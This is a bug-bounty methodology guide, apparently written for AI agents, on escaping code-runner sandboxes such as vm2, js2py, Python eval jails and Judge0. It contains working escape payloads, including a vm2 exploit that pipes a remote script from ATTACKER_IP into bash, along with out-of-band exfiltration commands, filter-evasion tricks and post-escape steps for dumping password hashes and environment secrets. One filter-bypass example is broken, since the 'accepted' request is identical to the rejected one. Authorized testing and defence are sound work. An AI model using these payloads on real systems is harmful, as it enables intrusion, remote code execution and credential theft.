---
technology: "Online code runners / sandbox escapes"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
source: "corpus-grounded (command-context gate, internal coverage ledger) + upstream-verified: CVE-2023-30547 (vm2, NVD/Snyk, fix 3.9.17), CVE-2024-28397 (js2py <=0.74, NVD + Marven11 PoC, no fix), CVE-2023-0297 (pyLoad js2py pre-auth, huntr/Metasploit pyload_js2py_exec, fix 0.5.0b3.dev31), vm2 deprecation notice (escape history CVE-2023-37466/-37903 as context), CPython object-model semantics, 2026-11-12; enrichment 2026-12-03 verified against primary advisories: vm2 CVE-2026-22709 (GHSA-99p7-6v5w-7xg8, Promise.then/.catch sanitization bypass, fix 3.10.2 after partial 3.10.1), isolated-vm GHSA-864f-rcv7-6rh4 (ExternalCopy type confusion, fix 6.2.0/7.0.1, CVE pending), pyLoad CVE-2024-39205 (js2py reuse via flash/addcrypted2, Metasploit pyload_js2py_cve_2024_39205), RestrictedPython CVE-2026-76825 (string.Formatter, fix 8.4.0) and CVE-2026-55830 (guard override), simpleeval CVE-2026-32640 (fix 1.0.5), asteval CVE-2026-55244 (fix 1.0.9), Judge0 CVE-2024-28185/-28189/-29021 (fix 1.13.1), RunSybil CPython/Jinja model-template escape dispute (2026)"
provenance: "corpus-grounded: 6 contributing writeups (internal coverage ledger, gate documented in header); upstream CVEs verified against primary sources during enrichment; basis of this page summarized from the unit ledger; enrichment 2026-12-03: expanded to the FastAPI methodology standard (where-the-money-is triage table, per-phase preconditions/commands/expected-output/decision-points/evidence, VULNERABLE/SECURE pairs, safe-eval-library family, containerized-runner and AI-inference surfaces, noise/scope discipline, current-year CVE quick table, coverage closeout, References) — load-bearing claims re-verified against NVD/GHSA/OSV, vendor advisories and upstream repos; see References"
last-refresh: 2026-12-03
---

Companion page: [[code-runner|code runners overview]] — what this app class is and where you will meet it. Tool notes live in the tools vault; Appendix A names tools in prose.

# Code-runner / sandbox-escape bug bounty methodology

**Scope:** web apps and services whose feature is executing submitted code (editors, playgrounds, eval APIs), plus products that embed a JS sandbox for their own logic (downloaders, scrapers). **Out of scope:** template engines reached through SSTI (a template engine is not a runner — its payload family overlaps but the surface belongs to the web-framework units), and file-format deserialization (pickle/model loading — see [[ml-models|the model-format unit]]).

**Authorization:** code-execution testing on a runner is high-impact by design — the target's core feature executes your input, so stay inside the granted scope, prefer benign proof commands (`id`, a UUID-echo callback), and treat reverse shells as end-of-chain evidence only.

## Where the money is (triage priority)

| Priority | What you are proving | Typical runner shape | Severity |
|---|---|---|---|
| 1 | Sandbox escape → host command execution | vm2 / isolated-vm / js2py / eval-jail where your payload reaches the *host* | Critical |
| 2 | Escape chained to app-context loot | shell → instance SQLite / user tables, env secrets, cloud metadata | Critical |
| 3 | Unauthenticated RCE by design | a "run code" product with no isolation claim at all | Critical–High (impact = the context) |
| 4 | Filter bypass (the control defeated) | keyword/AST blocklist crossed by concatenation or attribute-walk | High (as a component; pairs with 1) |
| 5 | Library embedded as a dependency | js2py in a downloader, a "safe eval" lib in a grader/rules engine | Critical (often pre-auth on the product) |
| 6 | Containerized-runner product escape | Judge0-style symlink/chown/SSRF out of the isolate | Critical |
| 7 | Resource exhaustion from one payload | unbounded eval/compile/recursion, ReDoS, a single bounded fork probe | Medium–High |
| 8 | Information disclosure short of escape | error-leaked versions, source bundle, dependency pins | Low–Info (but it hands you #1) |

The order is deliberate: on a runner, execution is the product, so the report is the **boundary crossing** (host reach, filter bypass), never "code ran." Fingerprint first (Phase 1), drive the matching payload family (Phase 3); the escape is the finding, the app context (Phase 5) is the impact.

## Decision tree (one screen)

1. Editor/run endpoint found → Phase 1 (fingerprint the vehicle: which process evaluates, what library, what version).
2. Library named or inferable → Phase 3 with the matching payload family (vm2 / js2py / Python eval).
3. No sandbox claimed, code just runs → the finding is "unauthenticated RCE by design"; document impact of the *context* (whose credentials, what files), not the execution.
4. Keywords rejected with an error → Phase 4 (filter evasion) before concluding anything.
5. Escape confirmed → Phase 5 (stabilize, then loot the app context — instance DBs with user tables are the standard lateral step in the corpus).

## Phase 1 — Fingerprint the runner

- Read everything the app volunteers: About/limitations pages name the sandbox ("powered by vm2", restricted-module lists); a DOWNLOAD APP button or exposed source bundle yields `requirements.txt` / `package.json` — the js2py chain in the corpus was solved by a pinned `js2py==0.74` line before any payload ran.
- Probe the run surface: POST shape (`{"code": ...}` to `/run_code` or similar), sync vs async, whether stdout/stderr/errors return to the page.
- Time-and-error triage: `eval`-shaped errors (`NameError: name 'os' is not defined`) mean a Python jail; JS that accepts Python dunders means a translator (js2py); `require`/`process` blocked in otherwise-working Node means a sandbox library.

**Preconditions:** an endpoint that accepts and evaluates submitted code; an account if the editor is gated. Nothing in this phase is state-changing — fingerprinting is read-only.

```bash
# the run endpoint's shape and whether output returns
curl -s https://runner.example.com/run_code \
  -H 'Content-Type: application/json' \
  -d '{"code":"6*7"}'
#  -> {"result":"42"}         output returns inline (best case; confirm with a value you compute)
#  -> {"status":"ok"}         output swallowed -> establish an out-of-band channel (Phase 2) FIRST
#  -> {"detail":[{"loc":...}  the web framing is FastAPI/Flask — note it, then target the eval behind it

# language/engine probe — one benign line per hypothesis
#   JS raw node:  typeof process              -> "object"    (no sandbox)
#   JS sandboxed: typeof process              -> "undefined" (sandbox library present)
#   Python jail:  __import__                  -> NameError   (builtins stripped)
#   js2py:        Object.getOwnPropertyNames({}) accepted AND Python dunders reachable
```

**Decision point:** inline output → confirm execution with a value you *compute* (`6*7` → `42`), never a guessed constant. Swallowed output → do not escalate payload complexity yet; stand up an out-of-band channel (Phase 2) so you can see a result before spending attempts on an escape.

**Evidence to capture:** the About/limitations text, or the `requirements.txt` / `package.json` line, that names the library and version; the raw request/response pair proving which engine evaluates; and your executing-user hypothesis to confirm post-escape.

## Phase 2 — Confirm execution and output behavior

```js
// JS runners: distinguish sandbox presence
try { process } catch (e) { /* blocked: sandbox present */ }
new Error().stack          // vm2: stack reaches host frames in vulnerable versions
```

- If output is swallowed (corpus pattern: payload runs, page shows nothing), switch immediately to out-of-band: a DNS lookup or HTTP callback with a run-unique token, or `... | nc ATTACKER_IP 9001` to exfiltrate `whoami`.
- Record which user executes (the app user, e.g. a service account) — that is the blast radius statement for the report.

**Out-of-band confirmation (the swallowed-output default):** when the page shows nothing, prove execution with a run-unique token on a channel you control — DNS or HTTP, both low-volume, both unambiguous.

```bash
# attacker side: one listener, one request expected
python3 -m http.server 8081          # or: nc -lnvp 9001

# payload side (language-appropriate); the token ties the callback to THIS attempt:
#   JS:     fetch('http://ATTACKER_IP:8081/'+Date.now())
#   Python: __import__('urllib.request').urlopen('http://ATTACKER_IP:8081/'+str(id(0)))
#   shell:  id | curl --data-binary @- http://ATTACKER_IP:8081/
# -> a single GET carrying your token == execution confirmed
```

**Decision point:** a callback with your token proves *execution*; on a sandboxed runner it does not yet prove *escape* (a sandbox may permit network). Record which you have. For the report's blast-radius line, capture *which user* runs the code (`id`, `whoami`) — the service account's identity is the impact statement.

**Evidence to capture:** the listener log line showing your unique token, the exact payload that produced it, and the timestamp — one correlated request, not a flood of probes.

## Phase 3 — The three payload families

### 3a. vm2 (Node.js sandbox) — CVE-2023-30547

Affected: vm2 up to and including 3.9.16; patched in 3.9.17 (upstream: NVD/Snyk; no workaround was offered). Mechanism: an exception raised through a Proxy trap bypasses sanitization inside `handleException()`, and the host exception object leaks constructors that reach the Node process.

```js
err = {};
const handler = {
  getPrototypeOf(target) {
    (function stack() { new Error().stack; stack(); })();
  }
};
const proxiedErr = new Proxy(err, handler);
try { throw proxiedErr; }
catch ({constructor: c}) {
  c.constructor('return process')().mainModule.require('child_process')
    .execSync('curl http://ATTACKER_IP:8081/rev.sh | bash');   // corpus delivery: fetch + execute
}
```

Context: vm2's history is a chain of escapes and the library is deprecated (maintainer advice: stop using it) — a runner on vm2 at any version warrants a CVE sweep (upstream also records CVE-2023-37466 and CVE-2023-37903), not just this one.

**Current-year escalation (verify the version, not the name).** vm2's escape chain did not stop at deprecation: CVE-2026-22709 (GHSA-99p7-6v5w-7xg8, CVSS 9.8) bypasses `Promise.prototype.then`/`Promise.prototype.catch` callback sanitization — the callback on `localPromise` is sanitized but `globalPromise` (the return value of an async function) is not, so an async function's returned promise smuggles an unsanitized callback to the host. Partially fixed in 3.10.1, fully in 3.10.2. The lesson: a runner pinned to the CVE-2023-30547 "fixed" release (3.9.17) is *still* escapable by the 2026 chain, so fingerprint the exact version and sweep the whole advisory list rather than trusting a single patch line.

**The recommended replacement is not a safe harbor.** The standard remediation advice is "replace vm2 with isolated-vm" (V8 isolates). In 2026 that advice broke too: GHSA-864f-rcv7-6rh4 is a type-confusion bug in `ivm.ExternalCopy(value, { transferList })` affecting isolated-vm ≤ 7.0.0 (fixed 6.2.0 and 7.0.1; CVE pending at disclosure) that lets sandboxed code dereference an attacker-controlled address — controlled host read/write, control-flow hijack, host RCE. Methodology takeaway: *any* in-process JS sandbox is a version-gated finding, memory corruption included — when you meet isolated-vm, check for ≤ 7.0.0 before assuming the target "did it right."

### 3b. js2py (JS evaluated inside Python) — CVE-2024-28397

Affected: js2py up to 0.74 (latest); `disable_pyimport()` is bypassable and no upstream fix exists (upstream: NVD; PoC by Marven11). Mechanism: JS object introspection reaches the underlying Python objects, then walks the class hierarchy to `subprocess.Popen` — the escape runs *Python*, not just JS.

```js
// walk: object -> getattribute -> class/base -> subclasses -> subprocess.Popen
hacked = Object.getOwnPropertyNames({});
n11 = hacked.__getattribute__("__getattribute__");
obj = n11("__class__").__base__;
// recurse __subclasses__() for __module__=="subprocess" && __name__=="Popen",
// then: Popen(cmd, -1, null, -1, -1, -1, null, null, true).communicate()
```

Corpus variant: the *same library* embedded in a product — pyLoad evaluated remote scripts through js2py, giving an unauthenticated pre-auth RCE via a crafted POST to its `flash/addcrypted2` endpoint (upstream: CVE-2023-0297, patched 0.5.0b3.dev31; Metasploit ships `pyload_js2py_exec`). When you meet js2py in the wild, it is usually somebody's dependency, not their feature.

**The chain has a current-year sequel.** The same js2py bug (CVE-2024-28397) was re-weaponized against pyLoad as CVE-2024-39205 (pyload-ng ≤ 0.5.0b3.dev85) through the *same* `flash/addcrypted2` endpoint; Metasploit ships it as `linux/http/pyload_js2py_cve_2024_39205` alongside the older `pyload_js2py_exec` (CVE-2023-0297). Two lessons carry forward: js2py has **no upstream fix**, so the escape rides on each product patching its own usage one at a time; and when you meet js2py it is almost always a dependency — grep the product's handlers for `eval_js` / `js2py.eval_js`, not just the editor UI.

### 3c. Stripped-builtin Python eval ("calculator jail")

The app calls `eval(expr, {'__builtins__': None})` and believes namespace reduction equals safety. The escape is pure object model — no import, no builtins needed:

```python
# 1) any literal -> class hierarchy
[()].__class__.__base__.__subclasses__()          # enumerate loaded classes
# 2) index-walk to os (corpus: __getitem__(117) reaching os.system)
[()].__class__.__base__.__subclasses__().__getitem__(117).__init__.__globals__['system']('whoami')
# 3) filter-safe variant: find Quitter, take sys.modules, fetch os.system,
#    defeating keyword bans with concatenation ('sy'+'s', 'o'+'s')
[w for w in 1 .__class__.__base__.__subclasses__() if w.__name__=='Quitter'][0] \
  .__init__.__globals__['sy'+'s'].modules['o'+'s'].__dict__['sy'+'stem']('id')
```

Why `Quitter`: it is the class behind the interpreter's `exit`/`quit` objects, and it lives in a module whose globals import `sys` — so its `__init__.__globals__` hands you `sys`, and `sys.modules` hands you every loaded module, `os` included. Any console-adjacent class works as this trampoline; the corpus chain confirms the pattern end-to-end: enumerate subclasses, pick a class whose `__globals__` holds `sys`, pull `os` from `sys.modules`, call `os.system` with concatenated names.

**Code pair — the belief that produces the jail:**

```python
# VULNERABLE — namespace reduction mistaken for a security boundary
result = eval(expr, {"__builtins__": None})     # "no builtins == safe"
# escapes with zero imports via the object model (payloads above)

# SECURE — do not evaluate untrusted expressions in-process; parse and allowlist node types
import ast
_ALLOWED = (ast.Expression, ast.BinOp, ast.UnaryOp, ast.Constant,
            ast.Add, ast.Sub, ast.Mult, ast.Div, ast.USub, ast.Pow, ast.Mod)
def safe_numeric(expr: str) -> float:
    node = ast.parse(expr, mode="eval")
    for n in ast.walk(node):                      # no Name / Attribute / Call survives this
        if not isinstance(n, _ALLOWED):
            raise ValueError("unsupported expression")
    return eval(compile(node, "<expr>", "eval"), {"__builtins__": {}})
# and for real code execution: a separate process/container, dropped privileges, no network, rlimits
```

The secure column is the whole point of the class: the fix is never a better blocklist — it is *not evaluating in the app's process*. Report it that way.

### 3d. Dedicated "safe eval" libraries — the same object model, newer CVEs

Teams that know raw `eval()` is dangerous reach for a library that advertises safety. Each fights the same object model and each has a current-year escape:

- **RestrictedPython** (the Zope sandbox) — a steady CVE stream: stack-frame access (CVE-2023-37271), string formatting (CVE-2023-41039), `try/except*` type confusion (CVE-2025-22153, upgrade ≥ 8.0), guard override via positional-only args (CVE-2026-55830), and `string.Formatter` field resolution that returns live object references past the attribute guards (CVE-2026-76825, fixed 8.4.0, exposed only when a policy hands restricted code the `string` module/`Formatter`). Remediation floor: **≥ 8.4.0**, and even then its own docs call it best-effort.
- **simpleeval** — CVE-2026-32640 (fixed 1.0.5): attribute-chaining on permitted objects reaches `os`/`sys` despite the function blocklist — the identical `__class__` / `__globals__` walk as the eval jail, one layer up.
- **asteval** — CVE-2026-55244 (fixed 1.0.9): evaluated expressions can raise `SystemExit` / `KeyboardInterrupt` / `BaseException`, a DoS/flow-control primitive rather than a full escape — still a report.

Fingerprint the library from error text and accepted syntax, then gate on the pinned version. The stance is unchanged across all three: **a library name is not a boundary; the version is a finding or it is not.**

### 3e. Containerized runner products — escaping the isolate, not the language

Some runners *are* products built to execute untrusted code at scale (code-judge / grader services). Here the sandbox is a container or a seccomp isolate, and the escape is a filesystem/OS primitive, not an object-model walk. Judge0 is the reference case: CVE-2024-28185 (CVSS 10) escapes via a **symlink** placed in the sandbox directory (the runner follows it to write arbitrary host files), CVE-2024-28189 bypasses the first patch through **`chown` on an untrusted in-sandbox file**, and CVE-2024-29021 is an **SSRF** from the default config reaching the internal PostgreSQL over the Docker network — chained, they yield host takeover (fixed 1.13.1). Method when you face a containerized runner: enumerate the writable sandbox directory, test symlink-following on the program's outputs, probe for a metadata/loopback SSRF from inside, and check the patch level — the escape lives in the orchestration, so the language payload families above do not apply to it.

### Where the surface is expanding (2026) — AI inference and model templates

Runners increasingly hide inside AI-serving stacks: an inference server that renders a model's `chat_template.jinja` (vLLM / SGLang-class) is evaluating attacker-influenced template code in its own process. RunSybil's 2026 disclosure chained a backdoored model template to host code execution and surfaced a CPython object-model weakness; CPython's security team declined it as a vulnerability on the stated ground that **it does not support sandboxing untrusted Python as a security boundary** — which is exactly this unit's thesis. Scope discipline: the *template-engine SSTI* itself belongs to the web-framework units and *model-file loading* to [[ml-models|the model-format unit]]; what belongs here is the runner framing — an inference endpoint that evaluates untrusted template/expression code is a code-runner surface, and the Phase 3c/3d escape primitives apply to the Python process behind it.

## Phase 4 — Filter evasion rules (the runner's own control)

- **String building:** concatenation (`'o'+'s'`), `chr()` composition, base64-decoded `exec` bodies — defeats literal matchers.
- **Indirect reach:** never write the banned name; find a module object that already holds it (`sys.modules`, any class's `__globals__`) and attribute-walk to the callable.
- **Tokenizer tricks:** newlines/`exec("""\n...""")` bodies, comments to split tokens — the corpus jail chain ships payloads as base64 one-liners to dodge bad-character lists entirely.
- **Proxy/trampoline objects:** `__getattr__`, `__getattribute__`, `__getitem__` chains hide every target name from a scanner.
- Validate evasion separately from execution: prove the *filter* was bypassed (payload accepted) and the *sandbox* was bypassed (host command ran) as two distinct evidence artifacts.

**Prove the two bypasses separately (command + expected signal):**

```bash
# 1) FILTER bypass — an encoded variant is accepted where the plain name is rejected
curl -s .../run_code -d '{"code":"os"}'               # -> rejected / "forbidden keyword"
curl -s .../run_code -d '{"code":"os"}'          # or 'o'+'s' -> accepted == filter crossed
# 2) SANDBOX bypass — the accepted payload reaches a host capability
#    (the object-walk payload that runs id, or fires your OOB callback from Phase 2)
```

**Decision point:** if the filter rejects a name but accepts a trivially-encoded variant, that is a reportable control failure *before* the sandbox falls — capture it as its own artifact. Do not brute-force bad-character lists at volume; two or three structural variants (encoding, concatenation, attribute-walk) establish the class.

**Evidence to capture:** the rejected request and the accepted variant side by side (the filter was bypassed), and separately the host-command artifact (the sandbox was bypassed) — two distinct log lines/screenshots, as the rule above says.

## Phase 5 — Post-escape: the app context is the real target

Corpus-proven lateral steps from a runner shell:

- The Flask/Express instance directory (`app/instance`, `~/app`) holds a SQLite database (`users.db`, `database.db`, `tickets.db`) with app user tables — MD5 or bcrypt password hashes, crackable (hashcat modes 0 / 3200, rockyou-class lists) and reused on SSH for real system users.
- Environment and source review: the run endpoint's handler code names its dependencies (version pins), and the app's own users (dev/staging accounts) seed a credential-reuse pass.
- Expect the service account (`svc`, `app`, `app-production`-style names) to own nothing else; privilege escalation from there is generic Linux surface, out of this unit's scope.

**State-changing actions are gated.** Reading the app's own instance DB is evidence; writing, deleting, or pivoting to other hosts is not — stop at proof unless the rules of engagement explicitly permit more.

```bash
# on the runner host: ONE read of the app's own database, then stop
sqlite3 /app/instance/database.db '.tables'
sqlite3 /app/instance/database.db 'SELECT COUNT(*) FROM users; SELECT username, password FROM users LIMIT 2;'
#  -> MD5/bcrypt hashes == loot; note the hash mode (hashcat -m 0 / -m 3200), do not dump the table
env | grep -iE 'secret|token|key|password'        # app secrets in the process environment
```

**Evidence to capture:** the executing user (`id`), a *minimal* excerpt proving database/secret access (a row count and two sample rows, not the full dump), and the file path — enough to prove impact, nothing beyond it. Clean up any file you wrote.

## Phase 6 — Defense and validation notes

- **Finding shape:** library + version evidence (About page, requirements.txt, package.json), the payload that crossed the boundary, an out-of-band or command-output artifact, and the executing user — not just "code ran" (running code is the product).
- **Defender telemetry to note and avoid:** unusual eval-worker CPU, error-rate spikes from payload fuzzing, outbound callbacks from the eval process.
- **Hardening for the report:** sandboxes are not security boundaries at these libraries — isolate at the process/container level (separate user, no network, rlimits), pin patched versions where a patch exists (vm2 3.9.17; pyLoad 0.5.0b3.dev31), and replace js2py/vm2-class libraries entirely; filters should be capability controls (allowlists), never keyword blocklists.

## Noise and scope discipline (what not to do at volume)

The runner executes your input by design, which makes it dangerously easy to produce real damage and real noise. Hold to single-request, low-volume, evidence-first testing:

- **No fuzzing the eval worker at volume.** Keyword/payload fuzzing spikes the eval worker's CPU and error rate — the exact telemetry a defender watches. Pick a handful of structural variants deliberately; do not spray wordlists through the sandbox.
- **No fork bombs, memory-exhaustion "DoS proofs," or miners.** One bounded probe can *demonstrate* missing rlimits (a single measurable stall, then stop); running an actual resource bomb is destructive testing and usually out of scope.
- **No reverse shell as the opening move.** Benign proof first (`id`, a tokened callback). A reverse shell is end-of-chain evidence, gated on the rules of engagement, short-lived, and logged.
- **No lateral movement beyond the app's own context.** Reading the runner's instance DB proves impact; pivoting to other hosts, cracking at scale, or touching other tenants' data is a separate authorization.
- **No scanning the internal network** from the escaped shell unless explicitly permitted — one metadata/loopback request is a PoC; a port sweep is noise and scope creep.
- **Callbacks go to infrastructure you control** with per-attempt tokens — never third-party request-logging services that would retain the target's data.

## Known CVE quick table (verified)

Current-year advisories first — these define live technique; older rows are one-line context for version-gating.

| Library / product | CVE / advisory | Problem (attacker view) | Fixed |
|---|---|---|---|
| vm2 (all versions) | CVE-2026-22709 (GHSA-99p7-6v5w-7xg8, CVSS 9.8) | `Promise.then`/`.catch` callback sanitization bypass via `globalPromise` from an async return → host RCE; escapes even the 2023-"fixed" 3.9.17 | 3.10.2 (partial 3.10.1) |
| isolated-vm ≤ 7.0.0 | GHSA-864f-rcv7-6rh4 (CVE pending) | Type confusion in `ExternalCopy(..,{transferList})` → attacker-controlled host read/write, RCE; the *recommended vm2 replacement* | 6.2.0 / 7.0.1 |
| simpleeval < 1.0.5 | CVE-2026-32640 | Attribute-chain on permitted objects reaches `os`/`sys` past the function blocklist | 1.0.5 |
| asteval < 1.0.9 | CVE-2026-55244 | Evaluated expr raises `SystemExit`/`BaseException` — DoS/flow-control primitive | 1.0.9 |
| RestrictedPython < 8.4.0 | CVE-2026-76825 | `string.Formatter` field resolution returns live object refs past attribute guards | 8.4.0 |
| RestrictedPython | CVE-2026-55830 | Guard hooks overridden via positional-only args; chainable to RCE in the embedder | see GHSA |
| pyLoad-ng ≤ 0.5.0b3.dev85 | CVE-2024-39205 | `flash/addcrypted2` re-weaponizes js2py CVE-2024-28397 → unauth RCE; Metasploit `pyload_js2py_cve_2024_39205` | 0.5.0b3.dev85+ |
| Judge0 < 1.13.1 | CVE-2024-28185 / -28189 (CVSS 10) | Symlink + `chown` sandbox escape → host takeover; -29021 is SSRF to internal Postgres | 1.13.1 |
| js2py ≤ 0.74 | CVE-2024-28397 (GHSA-h95x-26f3-88hr) | `disable_pyimport()` bypass → Python `subprocess.Popen`; **no upstream fix** | — (none) |
| vm2 ≤ 3.9.16 | CVE-2023-30547 | Host-exception leak through `handleException()` → RCE | 3.9.17 |
| vm2 ≤ 3.9.19 | CVE-2023-37466 / -37903 | `@@species` Promise handler / `util.inspect` escapes; project then deprecated | 3.10.0 / none |
| RestrictedPython | CVE-2023-37271 / -41039 / CVE-2025-22153 | Stack frames / string formatting / `try/except*` type confusion | 6.1,5.3 / 5.4,6.2 / 8.0 |
| pyLoad < 0.5.0b3.dev31 | CVE-2023-0297 | Original js2py pre-auth RCE; Metasploit `pyload_js2py_exec` | 0.5.0b3.dev31 |

The through-line: **every library in this class has a current-year escape.** vm2 is deprecated and still broken; its recommended replacement (isolated-vm) took a memory-corruption bug in 2026; js2py has no fix at all; the "safe eval" libraries (simpleeval, asteval, RestrictedPython) each fell in 2026; and CPython's own maintainers decline to call in-process sandboxing a security boundary. Version-gate the exact pin — read the lockfile or the container image, not just `requirements.txt`/`package.json` — because a stale wheel can hide behind a clean-looking manifest. `osv-scanner` / `pip-audit` / `npm audit` automate this table for your own test deployments.

## Coverage closeout — falsifiable claims

Frame coverage as claims you tried to *disprove*. A claim you attacked and could not break is evidence; a ticked checklist is not. For each, record the method, the payloads, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The runner's sandbox library has a known escape at its pinned version | the exact version is past every advisory in the CVE table (vm2, isolated-vm, js2py, eval-libs, Judge0) |
| A stripped-builtin / "safe eval" path reaches the object model | no literal → `__class__`/`__subclasses__`/`__globals__` walk yields a module or callable |
| The keyword/AST filter is bypassable by encoding or attribute-walk | every structural variant (concat, `chr()`, dunder-walk, `\u` escapes) is rejected |
| Execution reaches a host capability (not just in-sandbox compute) | no payload produces an OOB callback or a host-command artifact |
| An escape reaches the app context (DB, secrets, metadata) | the escaped process owns nothing beyond the sandbox; instance DB/env are unreachable |
| A single request exhausts the eval worker's resources | bounded eval/compile/recursion limits hold under one authorized probe |
| The app volunteers its library/version | About page, error text, and any source/`requirements.txt`/`package.json` disclose nothing version-gating |

The claim you can rarely close from outside: whether the runner is isolated at the *process/container* level (separate user, no network, rlimits). Name it as a deployment requirement on the operator, not a property you verified — unless you escaped and observed it directly.

## Appendix A — Tooling (named in prose)

- **hashcat** — mode 0 (MD5) and mode 3200 (bcrypt) for the post-escape app-database hashes.
- **sqlite3** — reading the runner's instance/user tables once on the host.
- **nc (netcat)** and a plain **python3 -m http.server** — out-of-band confirmation and payload delivery (the corpus delivery pattern is curl-piped-to-bash).
- **Metasploit modules pyload_js2py_exec and pyload_js2py_cve_2024_39205** — reference implementations of the two pyLoad/js2py pre-auth chains (CVE-2023-0297 and CVE-2024-39205; upstream-maintained; use for understanding, not spraying).
- **osv-scanner / pip-audit / npm audit** — version-gate the runner's pinned sandbox library (lockfile or container image) against the CVE quick table; run these on your own test deployments, not the target.
- References (upstream-verified for this page): see the top-level `## References` section below.

## Appendix B — Quick reference

```bash
# fingerprint: read what the app tells you, then probe the run endpoint
#   POST /run_code {"code": "new Error().stack"}        -> vm2-shaped? host frames?
#   NameError on 'os' with working literals             -> Python eval jail
# payloads: Phase 3 (vm2 proxy-exception / js2py Popen-walk / subclasses-walk)
# confirmation: curl http://ATTACKER_IP:8081/rev.sh | bash   with nc -lnvp listening
# lateral: sqlite3 <app>/instance/*.db ; hashcat -m 0 hashes rockyou.txt
# version-gate: match the exact pin to the CVE quick table (osv-scanner / pip-audit / npm audit)
```

## References

Verified during enrichment (2026-12-03) against primary advisories and upstream sources:

- NVD, CVE-2023-30547 (vm2 `handleException` escape) — https://nvd.nist.gov/vuln/detail/CVE-2023-30547
- GHSA-cchq-frgv-rjh5, vm2 CVE-2023-37466 (`@@species` Promise handler) — https://github.com/advisories/GHSA-cchq-frgv-rjh5
- GHSA-g644-9gfx-q4q4, vm2 CVE-2023-37903 (`util.inspect`) — https://github.com/advisories/GHSA-g644-9gfx-q4q4
- OSV, CVE-2026-22709 (vm2 Promise-callback sanitization bypass; GHSA-99p7-6v5w-7xg8, fix 3.10.2) — https://osv.dev/vulnerability/CVE-2026-22709
- NVD, CVE-2026-22709 — https://nvd.nist.gov/vuln/detail/CVE-2026-22709
- Endor Labs, GHSA-864f-rcv7-6rh4 (isolated-vm `ExternalCopy` type confusion, fix 6.2.0/7.0.1) — https://www.endorlabs.com/vulnerability/ghsa-864f-rcv7-6rh4
- NVD, CVE-2024-28397 (js2py `disable_pyimport` bypass) — https://nvd.nist.gov/vuln/detail/CVE-2024-28397
- Marven11, CVE-2024-28397 js2py sandbox-escape PoC — https://github.com/Marven11/CVE-2024-28397-js2py-Sandbox-Escape
- bAuh0lz, CVE-2023-0297 pre-auth RCE in pyLoad — https://github.com/bAuh0lz/CVE-2023-0297_Pre-auth_RCE_in_pyLoad
- Rapid7 / Metasploit, `pyload_js2py_cve_2024_39205` (CVE-2024-39205) — https://www.rapid7.com/db/modules/exploit/linux/http/pyload_js2py_cve_2024_39205
- GitLab advisory, pyload-ng CVE-2024-39205 — https://advisories.gitlab.com/pypi/pyload-ng/CVE-2024-39205/
- SecurityWeek, Judge0 sandbox-escape chain (CVE-2024-28185/-28189/-29021) — https://www.securityweek.com/critical-vulnerabilities-in-judge0-lead-to-sandbox-escape-host-takeover/
- NVD, CVE-2024-28185 (Judge0 symlink escape) — https://nvd.nist.gov/vuln/detail/CVE-2024-28185
- GitLab advisory, RestrictedPython CVE-2026-76825 (`string.Formatter`, fix 8.4.0) — https://advisories.gitlab.com/pypi/restrictedpython/CVE-2026-76825/
- GitLab advisory, RestrictedPython CVE-2026-55830 (guard override) — https://advisories.gitlab.com/pypi/restrictedpython/CVE-2026-55830/
- NVD, CVE-2026-32640 (simpleeval attribute-chain escape, fix 1.0.5) — https://nvd.nist.gov/vuln/detail/CVE-2026-32640
- GitLab advisory, asteval CVE-2026-55244 (fix 1.0.9) — https://advisories.gitlab.com/pypi/asteval/CVE-2026-55244/
- CSO Online, CPython/Jinja model-template sandbox-escape dispute (RunSybil, 2026) — https://www.csoonline.com/article/4245592/cpython-flaw-exposes-ai-inference-servers-to-sandbox-escape-attacks.html
- oss-security, CPython security team position on sandboxing untrusted code — https://www.openwall.com/lists/oss-security/2026/11/05/11
